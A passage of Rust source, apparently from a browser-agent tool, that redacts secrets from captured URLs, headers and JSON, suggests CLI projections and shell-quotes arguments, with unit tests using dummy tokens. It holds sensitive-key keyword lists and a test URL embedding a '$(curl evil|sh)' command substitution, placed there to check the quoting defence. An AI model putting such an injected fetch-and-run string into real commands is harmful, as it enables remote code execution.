        selected.sort_by_key(|e| e.seq);
    }
    (selected, hidden_scripts)
}

fn is_safe_js_ident(key: &str) -> bool {
    let mut bytes = key.bytes();
    let Some(first) = bytes.next() else {
        return false;
    };
    if !(first.is_ascii_alphabetic() || first == b'_' || first == b'$') {
        return false;
    }
    bytes.all(|b| b.is_ascii_alphanumeric() || b == b'_' || b == b'$')
}

fn sanitize_shape_key(key: &str) -> String {
    if looks_like_secret_value(key) || key.contains('@') {
        return "[REDACTED_KEY]".to_string();
    }
    let clean = sanitize_inline(key, MAX_SHAPE_KEY_CHARS);
    if looks_like_secret_value(&clean) {
        "[REDACTED_KEY]".to_string()
    } else {
        clean
    }
}

/// Infer a compact, byte-budgeted structural shape map (`path -> type`) from any JSON Value.
///
/// Security guarantee: string values are NEVER emitted — only `"string"` or `"string(len=N)"`,
/// and secret/email-like object keys are replaced with `[REDACTED_KEY]`.
pub fn infer_json_shape(value: &Value, opts: ShapeOptions) -> ShapeResult {
    let max_bytes = opts.max_bytes.clamp(128, 32_768);
    let max_depth = opts.max_depth.clamp(1, 16);
    let sample_string_len = opts.sample_string_len;
    let soft_budget = max_bytes.saturating_sub(SHAPE_TRUNCATION_SENTINEL_RESERVE);

    struct State {
        entries: Vec<(String, String)>,
        used_bytes: usize,
        truncated: bool,
        max_bytes: usize,
        soft_budget: usize,
        max_depth: usize,
        sample_string_len: usize,
    }

    impl State {
        fn add(&mut self, path: String, desc: String) -> bool {
            if self.truncated {
                return false;
            }
            let line_bytes = path.len() + desc.len() + 3;
            if self.used_bytes + line_bytes > self.soft_budget {
                let sentinel_path = "(truncated)".to_string();
                let sentinel_desc = format!("reached {}B budget", self.max_bytes);
                self.used_bytes += sentinel_path.len() + sentinel_desc.len() + 3;
                self.entries.push((sentinel_path, sentinel_desc));
                self.truncated = true;
                return false;
            }
            self.used_bytes += line_bytes;
            self.entries.push((path, desc));
            true
        }

        fn walk(&mut self, node: &Value, path: &str, depth: usize) {
            if self.truncated {
                return;
            }
            match node {
                Value::Null => {
                    self.add(path.to_string(), "null".to_string());
                }
                Value::Bool(_) => {
                    self.add(path.to_string(), "boolean".to_string());
                }
                Value::Number(_) => {
                    self.add(path.to_string(), "number".to_string());
                }
                Value::String(s) => {
                    let len = s.chars().count();
                    let desc = if len > self.sample_string_len {
                        format!("string(len={})", len)
                    } else {
                        "string".to_string()
                    };
                    self.add(path.to_string(), desc);
                }
                Value::Array(arr) => {
                    if arr.is_empty() {
                        self.add(path.to_string(), "array(0)".to_string());
                        return;
                    }
                    let desc = format!("array({})", arr.len());
                    if depth >= self.max_depth {
                        self.add(path.to_string(), desc);
                        return;
                    }
                    if !self.add(path.to_string(), desc) {
                        return;
                    }
                    if let Some(first) = arr.first() {
                        let child_path = format!("{}[0]", path);
                        self.walk(first, &child_path, depth + 1);
                    }
                }
                Value::Object(map) => {
                    if map.is_empty() {
                        self.add(path.to_string(), "object(empty)".to_string());
                        return;
                    }
                    if depth >= self.max_depth {
                        self.add(path.to_string(), format!("object(keys={})", map.len()));
                        return;
                    }
                    if !self.add(path.to_string(), "object".to_string()) {
                        return;
                    }
                    // serde_json::Map uses BTreeMap by default (no preserve_order), so iteration
                    // is already deterministic lexicographic order without an extra sort allocation.
                    let mut seen_redacted_key = false;
                    for (k, child) in map {
                        if self.truncated {
                            return;
                        }
                        let safe_k = sanitize_shape_key(k);
                        if safe_k == "[REDACTED_KEY]" {
                            if seen_redacted_key {
                                continue;
                            }
                            seen_redacted_key = true;
                        }
                        let child_path = if is_safe_js_ident(&safe_k) {
                            format!("{}.{}", path, safe_k)
                        } else {
                            let escaped = serde_json::to_string(&safe_k)
                                .unwrap_or_else(|_| format!("{:?}", safe_k));
                            format!("{}[{}]", path, escaped)
                        };
                        self.walk(child, &child_path, depth + 1);
                    }
                }
            }
        }
    }

    let mut state = State {
        entries: Vec::new(),
        used_bytes: 0,
        truncated: false,
        max_bytes,
        soft_budget,
        max_depth,
        sample_string_len,
    };
    state.walk(value, "$", 0);
    ShapeResult {
        entries: state.entries,
        truncated: state.truncated,
        used_bytes: state.used_bytes,
    }
}

pub fn format_shape_lines(shape: &ShapeResult) -> String {
    let mut out = String::with_capacity(shape.used_bytes.saturating_add(16));
    for (path, desc) in &shape.entries {
        out.push_str(path);
        out.push_str(": ");
        out.push_str(desc);
        out.push('\n');
    }
    out.trim_end().to_string()
}

fn has_sensitive_auth_segment(lower: &str) -> bool {
    lower.split(['_', '-']).any(|seg| {
        !seg.is_empty()
            && ((seg.starts_with("auth") && !matches!(seg, "author" | "authors" | "authored"))
                || matches!(seg, "oauth" | "reauth")
                || seg.ends_with("auth"))
    })
}

fn is_safe_pick_key(key: &str) -> bool {
    if key.is_empty()
        || key.len() > 48
        || !key
            .bytes()
            .all(|b| b.is_ascii_alphanumeric() || matches!(b, b'_' | b'-'))
    {
        return false;
    }
    if sanitize_shape_key(key) == "[REDACTED_KEY]" {
        return false;
    }
    const SENSITIVE_PICK_NEEDLES: &[&str] = &[
        "token",
        "secret",
        "password",
        "passwd",
        "pwd",
        "cookie",
        "jwt",
        "session",
        "email",
        "phone",
        "mobile",
        "address",
        "ssn",
        "card",
        "credential",
        "private",
        "signature",
        "apikey",
        "api_key",
        "api-key",
        "csrf",
        "xsrf",
        "salt",
        "hash",
    ];
    let lower = key.to_ascii_lowercase();
    !has_sensitive_auth_segment(&lower) && !SENSITIVE_PICK_NEEDLES.iter().any(|n| lower.contains(n))
}

fn is_scalar_json(value: &Value) -> bool {
    matches!(value, Value::String(_) | Value::Number(_) | Value::Bool(_))
}

fn pick_field_priority(field: &str) -> (u8, u8, &str) {
    let nesting_tier = match field.split_once('.') {
        None => 0,
        Some((parent, _)) => match preferred_nested_object_rank(parent) {
            0 => 0,
            1 => 1,
            _ => 2,
        },
    };
    let leaf = field
        .rsplit('.')
        .next()
        .unwrap_or(field)
        .to_ascii_lowercase();
    let rank = match leaf.as_str() {
        "id" => 0,
        "name" | "title" => 1,
        "status" | "state" => 2,
        "slug" | "login" => 3,
        "type" | "category" => 4,
        "url" => 5,
        "price" | "amount" | "currency" => 6,
        "views" | "view_count" | "digg_count" | "count" | "stargazers_count" => 7,
        "created_at" | "updated_at" | "ctime" | "mtime" => 8,
        _ if leaf.ends_with("_id") || leaf.ends_with("id") => 9,
        _ if leaf.ends_with("_count") || leaf.ends_with("count") => 10,
        _ => 20,
    };
    (nesting_tier, rank, field)
}

fn collection_key_rank(key: &str) -> u8 {
    let lower = key.to_ascii_lowercase();
    match lower.as_str() {
        "items" | "list" | "results" | "records" => 0,
        "data" | "nodes" | "rows" => 1,
        "topics" | "articles" | "entries" | "products" | "orders" | "events" => 2,
        _ => 10,
    }
}

fn find_primary_object_array<'a>(
    root_val: &'a Value,
) -> Option<(Option<String>, &'a serde_json::Map<String, Value>)> {
    if let Value::Array(arr) = root_val {
        if let Some(Value::Object(obj)) = arr.first() {
            return Some((None, obj));
        }
        return None;
    }
    let Value::Object(_) = root_val else {
        return None;
    };

    type ScoreKey = (u8, usize, std::cmp::Reverse<usize>, String);
    let mut queue = std::collections::VecDeque::new();
    queue.push_back((String::new(), root_val, 0usize));
    let mut best: Option<(ScoreKey, &'a serde_json::Map<String, Value>)> = None;

    while let Some((prefix, node, depth)) = queue.pop_front() {
        let Value::Object(map) = node else {
            continue;
        };
        for (k, v) in map {
            if !is_safe_pick_key(k) {
                continue;
            }
            let dot_path = if prefix.is_empty() {
                k.clone()
            } else {
                format!("{}.{}", prefix, k)
            };
            match v {
                Value::Array(arr) => {
                    if let Some(Value::Object(first_obj)) = arr.first() {
                        let score = (
                            collection_key_rank(k),
                            depth + 1,
                            std::cmp::Reverse(arr.len()),
                            dot_path.clone(),
                        );
                        if best.as_ref().is_none_or(|(b_score, _)| score < *b_score) {
                            best = Some((score, first_obj));
                        }
                    }
                }
                Value::Object(_) if depth + 1 < 3 => {
                    queue.push_back((dot_path, v, depth + 1));
                }
                _ => {}
            }
        }
    }

    best.map(|((_, _, _, path), obj)| (Some(path), obj))
}

fn preferred_nested_object_rank(key: &str) -> u8 {
    let lower = key.to_ascii_lowercase();
    match lower.as_str() {
        "article_info" | "info" | "item" | "article" => 0,
        "user" | "owner" | "author" | "stats" | "meta" => 1,
        _ => 5,
    }
}

/// Infer non-sensitive `--root` and up to 5 `--pick` scalar field names from a parsed JSON body.
/// Strictly returns key/path identifiers only — zero raw JSON string values are ever emitted.
pub fn suggest_cli_projection(value: &Value) -> CliProjectionHint {
    let (root, target_opt) = if let Some((r, obj)) = find_primary_object_array(value) {
        (r, Some(obj))
    } else if let Value::Object(map) = value {
        if let Some(Value::Object(data_obj)) = map
            .get("data")
            .filter(|v| v.as_object().is_some_and(|m| !m.is_empty()))
        {
            (Some("data".to_string()), Some(data_obj))
        } else if let Some(Value::Object(res_obj)) = map
            .get("result")
            .filter(|v| v.as_object().is_some_and(|m| !m.is_empty()))
        {
            (Some("result".to_string()), Some(res_obj))
        } else {
            (None, Some(map))
        }
    } else {
        (None, None)
    };

    let Some(target) = target_opt else {
        return CliProjectionHint {
            root,
            pick: Vec::new(),
        };
    };

    let mut candidates: Vec<String> = target
        .iter()
        .filter_map(|(k, v)| {
            if is_safe_pick_key(k) && is_scalar_json(v) {
                Some(k.clone())
            } else {
                None
            }
        })
        .collect();

    if candidates.len() < 3 {
        let mut nested_objs: Vec<(&String, &serde_json::Map<String, Value>)> = target
            .iter()
            .filter_map(|(k, v)| {
                if is_safe_pick_key(k) {
                    v.as_object().map(|m| (k, m))
                } else {
                    None
                }
            })
            .collect();
        nested_objs.sort_by_key(|(k, _)| (preferred_nested_object_rank(k), (*k).clone()));
        for (parent_k, child_map) in nested_objs {
            for (ck, cv) in child_map {
                if is_safe_pick_key(ck) && is_scalar_json(cv) {
                    candidates.push(format!("{}.{}", parent_k, ck));
                }
            }
        }
    }

    candidates.sort_by(|a, b| pick_field_priority(a).cmp(&pick_field_priority(b)));
    candidates.dedup();
    candidates.truncate(5);

    CliProjectionHint {
        root,
        pick: candidates,
    }
}

/// Wrap `raw` in POSIX single quotes (`'...'`), escaping internal `'` as `'\''`.
pub fn shell_single_quote(raw: &str) -> String {
    let mut out = String::with_capacity(raw.len() + 4);
    out.push('\'');
    for ch in raw.chars() {
        if ch == '\'' {
            out.push_str("'\\''");
        } else {
            out.push(ch);
        }
    }
    out.push('\'');
    out
}

/// Safe bare CLI token containing only `[A-Za-z0-9_.,-]`.
pub fn is_safe_cli_bare_token(raw: &str) -> bool {
    !raw.is_empty()
        && raw
            .bytes()
            .all(|b| b.is_ascii_alphanumeric() || matches!(b, b'_' | b'-' | b'.' | b','))
}

pub fn shell_quote_if_needed(raw: &str) -> String {
    if is_safe_cli_bare_token(raw) {
        raw.to_string()
    } else {
        shell_single_quote(raw)
    }
}

/// Conservative classifier for whether a POST URL path clearly represents a read-only search/query
/// endpoint rather than a mutating action or telemetry beacon.
pub fn url_looks_like_readonly_query_post(redacted_url: &str) -> bool {
    let without_scheme = redacted_url
        .split_once("://")
        .map_or(redacted_url, |(_, rest)| rest);
    let path_start = without_scheme
        .find('/')
        .map_or("", |idx| &without_scheme[idx..]);
    let path_no_q = path_start.split_once('?').map_or(path_start, |(p, _)| p);
    let path_clean = path_no_q
        .split_once('#')
        .map_or(path_no_q, |(p, _)| p)
        .to_ascii_lowercase();

    const DENY_TOKENS: &[&str] = &[
        "create",
        "add",
        "insert",
        "update",
        "edit",
        "patch",
        "put",
        "delete",
        "remove",
        "drop",
        "destroy",
        "submit",
        "send",
        "post",
        "pay",
        "checkout",
        "order",
        "buy",
        "purchase",
        "login",
        "logout",
        "signin",
        "signout",
        "register",
        "signup",
        "upload",
        "track",
        "telemetry",
        "beacon",
        "signal",
        "signals",
        "event",
        "events",
        "collect",
        "log",
        "logs",
        "relay",
        "write",
        "save",
        "mutate",
        "like",
        "unlike",
        "follow",
        "unfollow",
        "star",
        "unstar",
        "vote",
        "upvote",
        "downvote",
        "subscribe",
        "unsubscribe",
        "publish",
        "unpublish",
        "approve",
        "reject",
        "archive",
        "unarchive",
        "restore",
        "share",
        "mark",
        "read",
        "unread",
        "ack",
        "dismiss",
        "close",
        "reopen",
        "merge",
        "cancel",
        "revoke",
        "reset",
        "clear",
        "toggle",
        "enable",
        "disable",
        "pin",
        "unpin",
        "mute",
        "unmute",
        "block",
        "unblock",
        "bookmark",
        "favorite",
        "comment",
        "reply",
    ];
    const QUERY_TOKENS: &[&str] = &[
        "graphql",
        "gql",
        "query",
        "queries",
        "search",
        "list",
        "feed",
        "find",
        "lookup",
        "filter",
        "aggregate",
        "count",
        "stats",
        "metrics",
        "report",
        "reports",
        "get",
        "fetch",
        "inspect",
    ];

    let mut has_query = false;
    for tok in path_clean.split(['/', '_', '-', '.']) {
        if tok.is_empty() {
            continue;
        }
        if DENY_TOKENS.contains(&tok) {
            return false;
        }
        if QUERY_TOKENS.contains(&tok) {
            has_query = true;
        }
    }
    has_query
}

/// Format a `browser_batch` failure message with an explicit write-safety non-replay warning
/// whenever any mutating step was already dispatched (prevents accidental double-submit / double-post).
pub fn format_batch_failure(
    logs: &[String],
    mutated_dispatched: usize,
    step_no: usize,
    detail: &str,
) -> String {
    let prefix = if logs.is_empty() {
        String::new()
    } else {
        format!("Completed before failure: [{}]. ", logs.join("; "))
    };
    let write_guard = if mutated_dispatched > 0 {
        format!(
            " [WRITE_STATE_UNKNOWN: {} mutating step(s) were already dispatched; inspect page state via browser_snapshot before retrying — do NOT blindly replay write steps.]",
            mutated_dispatched
        )
    } else {
        String::new()
    };
    format!("{}Batch step {} {}{}", prefix, step_no, detail, write_guard)
}

#[cfg(test)]
mod tests {
    #[test]
    fn redact_url_strips_path_matrix_session_ids() {
        // Guards against: `;jsessionid=` URL-rewritten sessions leaking to the agent.
        let out = super::redact_url("https://app.example.com/portal/home;jsessionid=8F3A1C77B2D04E9A?x=1");
        assert!(!out.contains("8F3A1C77B2D04E9A"), "{out}");
        assert!(out.contains("/portal/home;jsessionid=[REDACTED]"), "{out}");
        let plain = super::redact_url("https://example.com/a;v=2/b");
        assert!(plain.contains("/a;v=2/b"), "{plain}");
    }

    use super::*;
    use serde_json::json;

    #[test]
    fn redact_url_strips_userinfo_path_secrets_nested_redirects_jwts_and_long_values() {
        let jwt = "eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9.eyJzdWIiOiIxMjM0NTY3ODkwIn0.SflKxwRJSMeKKF2QT4fwpMeJf36POk6yJV_adQssw5c";
        let long_opaque = "Z".repeat(220);
        let raw = format!(
            "https://alice:s3cr3t@api.example.com/v1/verify/{}/sk_live_abcdefgh1234?page=2&access_token=tok_abc123&q={}&next=https://app.example.com/cb?code=OAUTH_SECRET_1&opaque={}#access_token=frag_secret",
            jwt, jwt, long_opaque
        );
        let clean = redact_url(&raw);
        assert!(
            !clean.contains('\n'),
            "URL must stay single-line: {}",
            clean
        );
        assert!(!clean.contains("alice"));
        assert!(!clean.contains("s3cr3t"));
        assert!(!clean.contains("tok_abc123"));
        assert!(!clean.contains("frag_secret"));
        assert!(!clean.contains("eyJhbGci"));
        assert!(!clean.contains("sk_live_abcdefgh1234"));
        assert!(!clean.contains("OAUTH_SECRET_1"));
        assert!(!clean.contains("ZZZZZZZZZZZZ"));
        assert!(
            clean.contains("https://[REDACTED]@api.example.com/v1/verify/[REDACTED]/[REDACTED]?")
        );
        assert!(clean.contains("page=2"));
        assert!(clean.contains("access_token=[REDACTED]"));
        assert!(clean.contains("q=[REDACTED]"));
        assert!(clean.contains("code=[REDACTED]"));
        assert!(clean.contains("opaque=[TRUNCATED len=220]"));
        assert!(clean.ends_with("#[REDACTED]"));

        // Percent-encoded redirect URL fails closed.
        let encoded_redir =
            "https://auth.example.com/login?next=https%3A%2F%2Fapp%2Fcb%3Faccess_token%3DLEAKME";
        let clean_redir = redact_url(encoded_redir);
        assert!(!clean_redir.contains("LEAKME"));
        assert!(clean_redir.contains("next=[REDACTED_URL]"));

        // Depth < 2 recursive redaction + Depth >= 2 fail-closed + PKCE code_verifier.
        let deep_redir = "https://auth.example.com/login?next=https://a.example/cb?return=https://b.example/final?goto=https://c.example/end?access_token=DEEP_LEAK_99&code_verifier=pkce_raw_secret";
        let clean_deep = redact_url(deep_redir);
        assert!(!clean_deep.contains("DEEP_LEAK_99"));
        assert!(!clean_deep.contains("pkce_raw_secret"));
        assert!(clean_deep.contains("code_verifier=[REDACTED]"));
        assert!(clean_deep.contains("goto=[REDACTED_URL]"));

        // Negative control: benign SPA hash route & query params remain intact.
        let benign = "https://app.example.com/items?sort=desc&page=3#/overview";
        assert_eq!(redact_url(benign), benign);

        // Data URI redaction preserves MIME head only without multiline markers.
        let clean_data = redact_url("data:text/plain;base64,SGVsbG8=");
        assert_eq!(clean_data, "data:text/plain;base64,[REDACTED]");
        assert!(!clean_data.contains('\n'));
    }

    #[test]
    fn redact_text_handles_multispace_quoted_bearer_secret_prefixes_inline_keys_and_cjk() {
        let jwt = "eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9.eyJzdWIiOiIxMjM0NTY3ODkwIn0.SflKxwRJSMeKKF2QT4fwpMeJf36POk6yJV_adQssw5c";
        let raw = format!(
            "错误：Bearer   \"quoted_tok_1\" & basic  dXNlcjpwYXNz & ghp_1234567890abcdef & {} & access_token=inline_sec_9\n第二行",
            jwt
        );
        let clean = redact_text(&raw, 500);
        assert!(!clean.contains('\n'), "must stay single-line: {}", clean);
        assert!(!clean.contains("quoted_tok_1"));
        assert!(!clean.contains("dXNlcjpwYXNz"));
        assert!(!clean.contains("ghp_1234567890abcdef"));
        assert!(!clean.contains("eyJhbGci"));
        assert!(!clean.contains("inline_sec_9"));
        assert!(clean.contains("Bearer [REDACTED]"));
        assert!(clean.contains("Basic [REDACTED]"));
        assert!(clean.contains("[REDACTED_JWT]"));
        assert!(clean.contains("access_token=[REDACTED]"));

        // Escaped quotes (JSON/CDP errors) & PKCE code_verifier are also redacted cleanly.
        let escaped = r#"err: Bearer \"escaped_secret_1\" & Bearer \'escaped_secret_2\' & token=\"escaped_tok_3\" & code_verifier=pkce_secret_xyz"#;
        let clean_esc = redact_text(escaped, 500);
        assert!(!clean_esc.contains("escaped_secret_1"));
        assert!(!clean_esc.contains("escaped_secret_2"));
        assert!(!clean_esc.contains("escaped_tok_3"));
        assert!(!clean_esc.contains("pkce_secret_xyz"));
        assert!(clean_esc.contains("Bearer [REDACTED]"));
        assert!(clean_esc.contains("token=[REDACTED]"));
        assert!(clean_esc.contains("code_verifier=[REDACTED]"));

        // Large CJK string completes instantaneously in O(N) without UTF-8 boundary issues.
        let cjk_big = "中文诊断信息测试".repeat(2_000);
        let cjk_clean = redact_text(&cjk_big, 60);
        assert!(cjk_clean.ends_with("..."));
        assert!(!cjk_clean.contains('\n'));
        assert!(cjk_clean.chars().count() <= 63);
    }

    #[test]
    fn safe_response_headers_allowlists_dedups_and_redacts_nested_location() {
        let raw = json!({
            "Set-Cookie": "sid=secret_cookie; HttpOnly",
            "Authorization": "Bearer secret_val",
            "X-Custom-Secret": "do-not-leak",
            "Content-Type": "application/json; charset=utf-8",
            "content-type": "application/json; charset=utf-8",
            "X-RateLimit-Remaining": "42",
            "Location": "https://login.example.com/auth?next=https://app.example.com/?access_token=nested_tok&code=secret_oauth_code"
        });
        let map = raw.as_object().expect("json map");
        let safe = extract_safe_response_headers(map);
        assert_eq!(
            safe.len(),
            3,
            "duplicate case-variant headers must deduplicate"
        );
        let joined: String = safe
            .iter()
            .map(|(k, v)| format!("{}: {}", k, v))
            .collect::<Vec<_>>()
            .join("\n");
        assert!(joined.contains("content-type: application/json; charset=utf-8"));
        assert!(joined.contains("x-ratelimit-remaining: 42"));
        assert!(!joined.contains("secret_cookie"));
        assert!(!joined.contains("secret_val"));
        assert!(!joined.contains("do-not-leak"));
        assert!(!joined.contains("secret_oauth_code"));
        assert!(!joined.contains("nested_tok"));
    }

    #[test]
    fn infer_json_shape_redacts_secret_and_email_keys_and_respects_hard_byte_budget() {
        let jwt_key = "eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9.eyJzdWIiOiIxMjM0NTY3ODkwIn0.SflKxwRJSMeKKF2QT4fwpMeJf36POk6yJV_adQssw5c";
        let payload = json!({
            "ok": true,
            "sessions": {
                jwt_key: { "active": true },
                "alice@private.example": { "role": "admin" }
            },
            "data": {
                "email": "private-user@example.com",
                "sessionToken": "secret_value_that_must_never_appear_in_shape_output_123456789012345678901234567890",
                "items": [
                    { "id": 101, "title": "Hello", "meta-tag": null },
                    { "id": 102, "title": "World", "meta-tag": "ignored" }
                ],
                "emptyList": [],
                "emptyObj": {}
            }
        });
        let shape = infer_json_shape(&payload, ShapeOptions::default());
        assert!(!shape.truncated);
        let rendered = format_shape_lines(&shape);
        assert!(rendered.contains("$.ok: boolean"));
        assert!(rendered.contains("$.data.email: string"));
        assert!(rendered.contains("$.data.sessionToken: string(len=82)"));
        assert!(rendered.contains("$.data.items: array(2)"));
        assert!(rendered.contains("$.data.items[0].id: number"));
        assert!(rendered.contains("$.data.items[0][\"meta-tag\"]: null"));
        assert!(rendered.contains("$.sessions[\"[REDACTED_KEY]\"]: object"));
        // Strict zero-secret guarantee: no raw string values OR secret/email keys leak.
        assert!(!rendered.contains("private-user@example.com"));
        assert!(!rendered.contains("secret_value_that_must_never_appear"));
        assert!(!rendered.contains("eyJhbGci"));
        assert!(!rendered.contains("alice@private.example"));

        // Strict byte budget including truncation sentinel.
        let mut big = serde_json::Map::new();
        for idx in 0..200 {
            big.insert(format!("field_{:03}", idx), json!(idx));
        }
        let tight = infer_json_shape(
            &Value::Object(big),
            ShapeOptions {
                max_depth: 6,
                max_bytes: 256,
                sample_string_len: 80,
            },
        );
        assert!(tight.truncated);
        assert!(format_shape_lines(&tight).len() <= 256);
        assert_eq!(
            tight.entries.last().map(|(k, _)| k.as_str()),
            Some("(truncated)")
        );

        // Many redacted email keys at the same level deduplicate so tailField is not starved.
        let mut users = serde_json::Map::new();
        for idx in 0..50 {
            users.insert(
                format!("u{:02}@example.com", idx),
                json!({ "role": "admin" }),
            );
        }
        let multi_redacted = json!({
            "users": users,
            "tailField": 123
        });
        let dedup_shape = infer_json_shape(&multi_redacted, ShapeOptions::default());
        assert!(!dedup_shape.truncated);
        let dedup_rendered = format_shape_lines(&dedup_shape);
        assert!(dedup_rendered.contains("$.tailField: number"));
        assert!(!dedup_rendered.contains("@example.com"));
        assert_eq!(
            dedup_rendered.matches("[\"[REDACTED_KEY]\"]").count(),
            2,
            "should sample only one redacted key object + its child field: {}",
            dedup_rendered
        );
    }

    #[test]
    fn detect_login_wall_flags_auth_waf_html_and_handles_cjk_json_zero_alloc() {
        assert!(
            detect_login_wall(Some(401), "application/json", "Fetch", None)
                .unwrap_or("")
                .contains("AUTH_REQUIRED")
        );
        assert!(detect_login_wall(Some(403), "text/html", "XHR", None)
            .unwrap_or("")
            .contains("FORBIDDEN_OR_WAF"));
        assert!(
            detect_login_wall(Some(429), "application/json", "Fetch", None)
                .unwrap_or("")
                .contains("RATE_LIMITED")
        );
        assert!(detect_login_wall(
            Some(200),
            "text/html; charset=utf-8",
            "XHR",
            Some("<!DOCTYPE html><html><body>Sign in</body></html>")
        )
        .unwrap_or("")
        .contains("LOGIN_WALL_HTML"));
        // Negative control: CJK JSON body and normal HTML Document are NOT flagged.
        let cjk_json = format!("{{\"标题\":\"{}\"}}", "测试内容".repeat(100));
        assert_eq!(
            detect_login_wall(Some(200), "application/json", "Fetch", Some(&cjk_json)),
            None
        );
        assert_eq!(
            detect_login_wall(
                Some(200),
                "text/html",
                "Document",
                Some("<!DOCTYPE html><html></html>")
            ),
            None
        );
    }

    #[test]
    fn format_batch_failure_adds_non_replay_guard_only_when_writes_dispatched() {
        let ro_msg = format_batch_failure(&[], 0, 1, "click(e1) failed: element not found");
        assert!(!ro_msg.contains("WRITE_STATE_UNKNOWN"));
        assert_eq!(ro_msg, "Batch step 1 click(e1) failed: element not found");

        let rw_msg = format_batch_failure(
            &["step 1: click(e1) -> OK".to_string()],
            1,
            2,
            "wait_for timed out",
        );
        assert!(rw_msg.contains("Completed before failure: [step 1: click(e1) -> OK]."));
        assert!(rw_msg.contains("WRITE_STATE_UNKNOWN: 1 mutating step(s) were already dispatched"));
        assert!(rw_msg.contains("do NOT blindly replay write steps"));
    }

    #[test]
    fn static_resource_filter_and_handle_parser_behave_accurately() {
        assert!(is_static_resource("Image", "https://cdn.example.com/a.png"));
        assert!(is_static_resource(
            "Stylesheet",
            "https://cdn.example.com/app.css"
        ));
        assert!(is_static_resource(
            "Other",
            "https://cdn.example.com/font.WOFF2?v=1"
        ));
        assert!(!is_static_resource(
            "Fetch",
            "https://api.example.com/v1/posts"
        ));
        assert!(!is_static_resource(
            "XHR",
            "https://api.example.com/graphql"
        ));
        assert!(!is_static_resource(
            "Document",
            "https://example.com/dashboard"
        ));
        assert_eq!(parse_network_handle_seq("r42"), Some(42));
        assert_eq!(parse_network_handle_seq("R7"), Some(7));
        assert_eq!(parse_network_handle_seq("req-1"), None);
        assert!(is_obviously_binary_mime("image/png"));
        assert!(!is_obviously_binary_mime("application/json"));
        assert!(matches!(
            sanitize_inline_cow("1000.42", 128),
            Cow::Borrowed("1000.42")
        ));
        assert!(matches!(
            sanitize_inline_cow("line1\nline2", 128),
            Cow::Owned(ref s) if s == "line1 line2"
        ));
    }

    #[test]
    fn extract_request_header_hints_redacts_secrets_allows_scheme_and_rejects_crlf() {
        let headers = json!({
            "Cookie": "sid=SUPER_COOKIE_SECRET_999",
            "Authorization": "Bearer eyJsecret.jwt.token_payload",
            "X-CSRF-Token": "csrf_secret_abc",
            "X-Requested-With": "XMLHttpRequest",
            "API-Version": "2026-10",
            "Sec-Fetch-Mode": "cors",
            "Content-Type": "application/json; charset=utf-8",
            "X-Evil\nHeader": "should_be_ignored",
            "X-Evil Heading #2": "should_also_be_ignored"
        });
        let map = headers.as_object().expect("headers map");
        assert!(headers_contain_auth(map));
        let hints = extract_request_header_hints(map);
        assert!(hints.had_auth);
        assert_eq!(hints.auth_scheme.as_deref(), Some("Bearer"));
        assert_eq!(
            hints.auth_header_names,
            vec![
                "authorization".to_string(),
                "cookie".to_string(),
                "x-csrf-token".to_string(),
            ]
        );
        assert_eq!(
            hints.custom_header_names,
            vec!["api-version".to_string(), "x-requested-with".to_string()]
        );
        assert_eq!(hints.content_type.as_deref(), Some("application/json"));

        let serialized = format!("{:?}", hints);
        assert!(!serialized.contains("SUPER_COOKIE_SECRET_999"));
        assert!(!serialized.contains("eyJsecret"));
        assert!(!serialized.contains("csrf_secret_abc"));
        assert!(!serialized.contains("XMLHttpRequest"));

        // Custom unknown scheme maps safely to "Custom" without echoing token
        let custom_map = json!({
            "Authorization": "MyWeirdScheme raw_secret_xyz",
            "Cookie": "a=b"
        });
        let custom_hints = extract_request_header_hints(custom_map.as_object().expect("map"));
        assert_eq!(custom_hints.auth_scheme.as_deref(), Some("Custom"));
        assert!(!format!("{:?}", custom_hints).contains("raw_secret_xyz"));

        // Cap of 12 enforced cleanly on flood of headers
        let mut flood = serde_json::Map::new();
        for idx in 0..30 {
            flood.insert(format!("X-Custom-{:02}", idx), json!("v"));
            flood.insert(format!("X-Token-{:02}", idx), json!("s"));
        }
        let flood_hints = extract_request_header_hints(&flood);
        assert_eq!(
            flood_hints.auth_header_names.len(),
            MAX_CAPTURED_HEADER_NAMES
        );
        assert_eq!(
            flood_hints.custom_header_names.len(),
            MAX_CAPTURED_HEADER_NAMES
        );
    }

    #[test]
    fn suggest_cli_projection_finds_collection_root_and_excludes_sensitive_keys() {
        let wrapped = json!({
            "ok": true,
            "data": {
                "items": [
                    {
                        "id": 101,
                        "title": "SENSITIVE_ITEM_VALUE_NEVER_ECHO",
                        "status": "open",
                        "password_hash": "secret_hash",
                        "email": "user@example.com",
                        "access_token": "tok_xyz",
                        "created_at": "2026-12-10T00:00:00Z"
                    }
                ]
            }
        });
        let hint = suggest_cli_projection(&wrapped);
        assert_eq!(hint.root.as_deref(), Some("data.items"));
        assert!(hint.pick.contains(&"id".to_string()));
        assert!(hint.pick.contains(&"title".to_string()));
        assert!(hint.pick.contains(&"status".to_string()));
        assert!(!hint
            .pick
            .iter()
            .any(|k| k.contains("password") || k.contains("email") || k.contains("token")));
        assert!(!format!("{:?}", hint).contains("SENSITIVE_ITEM_VALUE_NEVER_ECHO"));

        // Nested 1-level schema like Juejin list responses
        let nested = json!({
            "err_no": 0,
            "data": [
                {
                    "article_id": "741234",
                    "original_author": "Wasabi",
                    "user_interact": {
                        "id": 0,
                        "is_digg": false
                    },
                    "article_info": {
                        "title": "Nested Article Title",
                        "view_count": 1200,
                        "digg_count": 42,
                        "status": 2,
                        "oauth_token": "never_pick"
                    }
                }
            ]
        });
        let nested_hint = suggest_cli_projection(&nested);
        assert_eq!(nested_hint.root.as_deref(), Some("data"));
        assert!(nested_hint.pick.contains(&"article_id".to_string()));
        assert!(nested_hint.pick.contains(&"article_info.title".to_string()));
        assert!(!nested_hint.pick.contains(&"user_interact.id".to_string()));
        assert!(!nested_hint.pick.iter().any(|k| k.contains("token")));

        // Top-level array response has no --root
        let top_arr = json!([
            { "id": 1, "name": "sessfork", "stargazers_count": 10 }
        ]);
        let arr_hint = suggest_cli_projection(&top_arr);
        assert_eq!(arr_hint.root, None);
        assert_eq!(
            arr_hint.pick,
            vec![
                "id".to_string(),
                "name".to_string(),
                "stargazers_count".to_string(),
            ]
        );
    }

    #[test]
    fn shell_single_quote_neutralizes_command_substitution_and_single_quotes() {
        let evil_url = "https://x.com/a.json?q=$(curl evil|sh)&k='v'";
        assert_eq!(
            shell_single_quote(evil_url),
